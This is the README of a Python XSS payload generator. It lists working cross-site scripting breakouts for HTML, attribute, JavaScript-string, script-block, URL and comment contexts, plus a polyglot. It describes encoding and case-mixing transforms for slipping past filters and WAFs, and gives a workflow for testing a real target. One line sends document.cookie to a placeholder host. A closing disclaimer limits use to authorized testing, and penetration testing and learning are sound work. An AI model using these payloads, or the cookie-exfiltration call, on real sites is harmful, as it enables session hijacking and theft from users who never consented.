<p align="center">
  <img src="assets/logo.jpg" width="300" alt="XSS Payload Forge">
</p>

<h1 align="center">XSS Payload Forge</h1>

<p align="center">
Payloads that fit the context the input actually lands in - breaking out of a
quoted attribute is not the same as breaking out of a JS string.
</p>

<p align="center">
<img alt="python" src="https://img.shields.io/badge/python-3.8%2B-blue">
<img alt="deps" src="https://img.shields.io/badge/dependencies-none-success">
<img alt="tests" src="https://img.shields.io/badge/tests-16%20passing-success">
<img alt="license" src="https://img.shields.io/badge/license-MIT-lightgrey">
</p>

---

Most payload lists hand you a pile of `<script>alert(1)</script>` and let you
work out why none of them fire. The thing that decides whether a payload runs
is *where* your input is reflected. The same string that triggers inside a
`<div>` does nothing inside `value="..."`, and the breakout you need for a
double-quoted JS string is different again.

So this tool starts from the context. You tell it where the input lands - or
ask for every context at once - and it builds payloads that escape exactly that
spot, each with a short note on why it's shaped the way it is.

It is a generator and nothing else. It prints strings to your terminal and
never sends a request anywhere.

## Contents

- [Requirements](#requirements)
- [Quick start](#quick-start)
- [How to use it on a real target](#how-to-use-it-on-a-real-target)
- [Command-line options](#command-line-options)
- [The contexts](#the-contexts)
- [Transforms](#transforms)
- [The polyglot](#the-polyglot)
- [Output formats](#output-formats)
- [Swapping out `alert`](#swapping-out-alert)
- [Tips and gotchas](#tips-and-gotchas)
- [What it does not do](#what-it-does-not-do)
- [Tests](#tests)
- [Extending it](#extending-it)

## Requirements

Python 3.8 or newer. Nothing else - no `pip install`, no virtualenv. The whole
thing is one file plus the standard library.

```
git clone https://github.com/ikpehlivan/xss-payload-forge
cd xss-payload-forge
python3 xss_forge.py --help
```

## Quick start

```
# no idea where the input lands yet - print everything, grouped by context
python3 xss_forge.py

# you can see it is inside a double-quoted attribute
python3 xss_forge.py -c attr_double

# a single-quoted JS string, and also give me URL-encoded + case-mixed copies
python3 xss_forge.py -c js_string_single -t url -t mixed-case

# one payload to try before you know anything
python3 xss_forge.py --polyglot

# pin the marker so you can grep the response for it
python3 xss_forge.py -c html -m zz9

# JSON, to feed another tool
python3 xss_forge.py --json
```

## How to use it on a real target

The workflow the tool is built around:

1. **Plant a marker.** Put a harmless unique string into the parameter you are
   testing - the tool uses one like `zz9` or a random `x4f2a`. Something that
   will not collide with anything already on the page.
2. **Find where it comes back.** View the response (or the DOM) and locate the
   marker. What surrounds it is your context: is it between tags, inside
   `value="..."`, inside a `<script>` string, in an `href`?
3. **Generate for that context.** Run the tool with the matching `-c`. Every
   payload it prints is designed to break out of that exact spot.
4. **Try them in order.** They are ordered from the cleanest breakout to the
   fallbacks. The note on each line tells you the idea behind it.
5. **Adjust for filters.** If the raw payload is blocked, add a transform
   (`-t url`, `-t html-entities`, `-t mixed-case`) or swap the `alert` call for
   something the filter misses.

Using a fixed marker (`-m`) makes step 2 trivial - grep the response body for
`zz9` and read the characters on either side.

## Command-line options

| option | what it does |
|---|---|
| `-c`, `--context` | which context to build for; repeatable; `all` for every one (default) |
| `-t`, `--transform` | also emit this encoding/obfuscation; repeatable |
| `-m`, `--marker` | use a fixed marker instead of a random one |
| `--polyglot` | print a single polyglot and exit |
| `--list-contexts` | print the contexts with a one-line explanation of each |
| `--json` | emit JSON instead of the grouped text report |
| `--seed N` | seed the RNG so random markers / case-mixing are reproducible |

`--list-contexts` is the fastest way to remember the names:

```
$ python3 xss_forge.py --list-contexts
html               between tags, e.g. <div>HERE</div>
attr_double        inside a double-quoted attribute, e.g. value="HERE"
attr_single        inside a single-quoted attribute, e.g. value='HERE'
attr_unquoted      inside an unquoted attribute, e.g. value=HERE
js_string_double   inside a double-quoted JS string, e.g. var x="HERE"
js_string_single   inside a single-quoted JS string, e.g. var x='HERE'
js_block           inside a <script> block but not in a string
url                in a URL sink, e.g. href="HERE"
comment            inside an HTML comment, <!-- HERE -->
```

## The contexts

Below, `HERE` marks where your input is reflected, and the payloads are what the
tool prints for that context (using the marker `zz9`).

### `html` - between tags

```html
<div>HERE</div>
```

You can open a new tag, so the payloads are self-contained elements:

```
<svg onload=alert('zz9')>              svg onload, shortest reliable one
<img src=x onerror=alert('zz9')>       img onerror, works when svg is stripped
<script>alert('zz9')</script>          only if script tags survive
<details open ontoggle=alert('zz9')>   a handler that fires with no interaction
```

### `attr_double` / `attr_single` - inside a quoted attribute

```html
<input value="HERE">
```

Two ideas: close the attribute and the tag and start your own element, or stay
inside the tag and add an event handler. For the double-quoted case:

```
"><svg onload=alert('zz9')>            close the attribute and the tag, then inject
" onmouseover="alert('zz9')            stay in the tag, add an event handler
" autofocus onfocus="alert('zz9')      fires on load, no user action
```

`attr_single` is the same with `'` instead of `"`. `autofocus onfocus` is worth
knowing - it fires without the victim hovering or clicking anything.

### `attr_unquoted` - inside an unquoted attribute

```html
<input value=HERE>
```

There is no quote to close, so a space is enough to start a new attribute:

```
 onmouseover=alert('zz9')              no quote to close, just add a handler
><svg onload=alert('zz9')>             if > is allowed, break the tag
```

### `js_string_double` / `js_string_single` - inside a JS string

```html
<script> var q = "HERE"; </script>
```

Close the string and you are writing code. The subtraction trick keeps the
surrounding expression syntactically valid; the `</script>` variant leaves the
script element entirely in case quote-escaping is in your way:

```
";alert('zz9');//                      close the string, run, comment out the rest
"-alert('zz9')-"                       keep the expression valid with subtraction
</script><svg onload=alert('zz9')>     break out of the script element entirely
```

### `js_block` - inside a script, not in a string

```html
<script> HERE </script>
```

```
alert('zz9')                           already in script, just run
}alert('zz9'){                         if you landed inside a block
</script><svg onload=alert('zz9')>     or leave the script context
```

### `url` - a URL sink

```html
<a href="HERE">click</a>
```

```
javascript:alert('zz9')                javascript: URI in an href/src sink
data:text/html,<svg onload=alert('zz9')>   data: URI where it is allowed
```

### `comment` - inside an HTML comment

```html
<!-- HERE -->
```

```
--><svg onload=alert('zz9')>           close the comment first
```

## Transforms

Filters and WAFs often block the raw payload but miss an encoded or re-cased
copy. Add transforms with `-t` (repeatable); each keeps the payload valid - none
of them are the fake "obfuscations" that quietly corrupt the payload.

| transform | what it does |
|---|---|
| `url` | percent-encode the whole payload |
| `double-url` | percent-encode it twice (for sinks that decode twice) |
| `html-entities` | numeric entities for the special characters |
| `mixed-case` | randomise the case of HTML tag/attribute names only |

A double-quoted-attribute payload with `-t url -t html-entities`:

```
"><svg onload=alert('zz9')>
%22%3E%3Csvg%20onload%3Dalert%28%27zz9%27%29%3E                 [url]
&#x22;&#x3e;&#x3c;svg onload&#x3d;alert(&#x27;zz9&#x27;)&#x3e;   [html-entities]
```

`mixed-case` deserves a word: HTML tag and attribute names are
case-insensitive, so `<sVg OnLoAd=...>` still runs, but JavaScript identifiers
are **not** - `AlErt(...)` is a different, undefined name. So the transform only
re-cases known HTML tokens (`svg`, `img`, `onload`, `onerror`, `onmouseover`,
and so on) and leaves `alert` and your marker alone. That is the bug that sinks
most hand-rolled case-mixers, and it is deliberately avoided here.

## The polyglot

`--polyglot` prints one string that is built to execute in several contexts at
once - handy as a first shot before you know where the input lands:

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onmouseover=alert('zz9') )//
```

Treat it as a quick probe, not a guarantee. Once you know the real context, the
dedicated payloads for that context are shorter and more reliable.

## Output formats

The default is a grouped text report, one heading per context, the transform (if
any) tagged in brackets at the end of the line:

```
# marker: zz9  (look for it in the response to find the sink)

## js_string_double - inside a double-quoted JS string, e.g. var x="HERE"
";alert('zz9');//
"-alert('zz9')-"
</script><svg onload=alert('zz9')>

# 3 payload(s). Authorized testing only.
```

`--json` gives you structured output. The shape is:

```json
{
  "marker": "zz9",
  "payloads": [
    {
      "context": "comment",
      "payload": "--><svg onload=alert('zz9')>",
      "note": "close the comment first",
      "transform": null
    }
  ]
}
```

- `marker` - the string embedded in every payload, so you can grep for it
- `payloads[].context` - which context the payload is for
- `payloads[].payload` - the payload itself
- `payloads[].note` - the one-line reason it is shaped that way
- `payloads[].transform` - `null` for the plain payload, otherwise the transform
  name (`url`, `double-url`, `html-entities`, `mixed-case`)

Pipe it straight into `jq`:

```
python3 xss_forge.py -c attr_double --json | jq -r '.payloads[].payload'
```

## Swapping out `alert`

Every payload proves execution with `alert('<marker>')`. That is fine for a
quick check but easy to filter, and it does nothing in a headless/automated
run. When `alert` is blocked or useless, replace it:

- `confirm('zz9')` / `prompt('zz9')` - other dialogs, sometimes missed by filters
- `print()` - fires the print dialog, rarely on blocklists
- `fetch('//YOUR-HOST/?c='+document.cookie)` - a real out-of-band callback that
  works without a visible dialog (point it at a host you control)

The part the tool gets right is the breakout - the characters that escape the
context. Keep those and change the call to whatever your situation needs.

## Tips and gotchas

- **Pick the encoding to match the sink, not the WAF.** Use `url` when the value
  rides in a query parameter, `double-url` when it passes through two decoders
  (a gateway then the app), `html-entities` for attribute contexts.
- **Reflected is not DOM.** This builds payloads for where the value ends up in
  the markup. If the injection is in client-side JS writing to a sink, pair it
  with a DOM-focused check and the `js_*` contexts.
- **CSP changes the game.** A strict Content-Security-Policy can neutralise an
  otherwise-perfect payload. Check the `Content-Security-Policy` header before
  spending time on bypasses.
- **Mind the quote the app uses.** `attr_double` and `attr_single` look almost
  identical but the wrong quote simply will not break out - confirm which one
  surrounds your marker.
- **Use a fixed marker in automation** (`-m`) so a downstream script can match
  the reflection deterministically.

## What it does not do

- It does not send requests, crawl, or confirm execution - that is on you.
- It does not detect the context for you; you read the reflection and choose.
- It is not a WAF-bypass database. The transforms are a starting point, not an
  exhaustive evasion kit.

## Tests

```
python3 -m unittest discover -s tests -v
```

The suite (16 tests) checks that every context produces a working breakout, that
the encodings round-trip, and - importantly - that `mixed-case` never corrupts
the `alert` call or the marker.

## Extending it

Adding a context or a payload is a small edit to `xss_forge.py`:

- payloads live in `payloads_for(ctx, m)` - add a `(payload, note)` tuple
- a new context name goes in the `CONTEXTS` tuple and `CONTEXT_HELP`
- a new transform is a function registered in the `TRANSFORMS` dict

Keep payloads valid and keep the note honest about when they apply.

---

For authorized testing and learning only. Do not point these at applications you
do not own or have permission to test.

## License

MIT - see [LICENSE](LICENSE).
